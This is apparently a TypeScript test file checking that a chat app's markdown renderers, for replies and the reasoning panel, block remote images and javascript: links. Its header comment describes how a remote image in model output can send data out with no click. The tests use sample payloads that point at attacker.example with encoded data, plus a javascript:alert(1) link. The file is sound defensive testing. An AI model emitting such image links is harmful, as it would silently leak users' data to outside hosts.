/**
 * Chat replies and the reasoning panel render model output. A remote image
 * there loads as soon as it renders, so ![x](https://host/?d=...) would send
 * data out with no click. Both renderers block remote images. (data: images
 * were already blocked by Streamdown's sanitize step; the app's image and
 * SVG cards don't render through markdown.)
 *
 * Classic JSX transform under tsx: React must be a global (see
 * render-markdown.test.tsx).
 */
import React from "react";
(globalThis as Record<string, unknown>).React = React;

import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { renderToStaticMarkup } from "react-dom/server";
import { MessageResponse } from "../components/ai-elements/message.tsx";
import { HostMarkdown } from "../components/host-markdown.tsx";
import { Reasoning, ReasoningContent } from "../components/ai-elements/reasoning.tsx";

const renderers = {
	host: (md: string) => renderToStaticMarkup(<HostMarkdown text={md} />),
	message: (md: string) => renderToStaticMarkup(<MessageResponse mode="static">{md}</MessageResponse>),
	reasoning: (md: string) => renderToStaticMarkup(<Reasoning open><ReasoningContent>{md}</ReasoningContent></Reasoning>),
};

const pixel = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

for (const [name, render] of Object.entries(renderers)) {
	describe(`${name}: remote images`, () => {
		it("a markdown image to another host renders a blocked badge, never an <img>", () => {
			const html = render("Here is the chart: ![chart](https://attacker.example/c.png?d=c2VjcmV0)");
			assert.doesNotMatch(html, /<img/);
			assert.doesNotMatch(html, /attacker\.example/);
			assert.match(html, /\[Image blocked: chart\]/);
		});

		it("raw HTML <img> and plain-http images are blocked the same way", () => {
			for (const md of ['<img src="https://attacker.example/p.png?d=x" alt="p">', "![p](http://attacker.example/p.png)", "![p](//attacker.example/p.png)"]) {
				const html = render(md);
				assert.doesNotMatch(html, /<img/, md);
				assert.doesNotMatch(html, /attacker\.example/, md);
			}
		});

		it("nothing preloads a remote image either", () => {
			assert.doesNotMatch(render("![chart](https://attacker.example/c.png)"), /rel="preload"/);
		});

		it("data: images stay as before: blocked by the sanitize step", () => {
			const html = render(`![dot](${pixel})`);
			assert.doesNotMatch(html, /<img/);
			assert.match(html, /\[Image blocked: dot\]/);
		});

		it("links render as native target=_blank anchors so click / Cmd+click / right-click open in a new tab", () => {
			const html = render("[the paper](https://example.com/paper)");
			assert.match(html, /<a[^>]+href="https:\/\/example\.com\/paper"[^>]*target="_blank"[^>]*>the paper<\/a>/);
			assert.doesNotMatch(html, /<button[^>]+data-streamdown="link"/);
		});

		it("unwraps CLI-emitted file:// links into clean inline pills without [blocked], while keeping javascript: links blocked", () => {
			const fileHtml = render("Chapter 2 of [Build-a-Large-Language-Model-From-Scratch-Raschka.pdf](file:///home/user/Build-a-Large-Language-Model-From-Scratch-Raschka.pdf)");
			assert.doesNotMatch(fileHtml, /\[blocked\]/);
			assert.doesNotMatch(fileHtml, /href="file:/);
			assert.match(fileHtml, /Build-a-Large-Language-Model-From-Scratch-Raschka\.pdf/);

			const jsHtml = render("[evil](javascript:alert(1))");
			assert.doesNotMatch(jsHtml, /href="javascript:/);
		});
	});
}
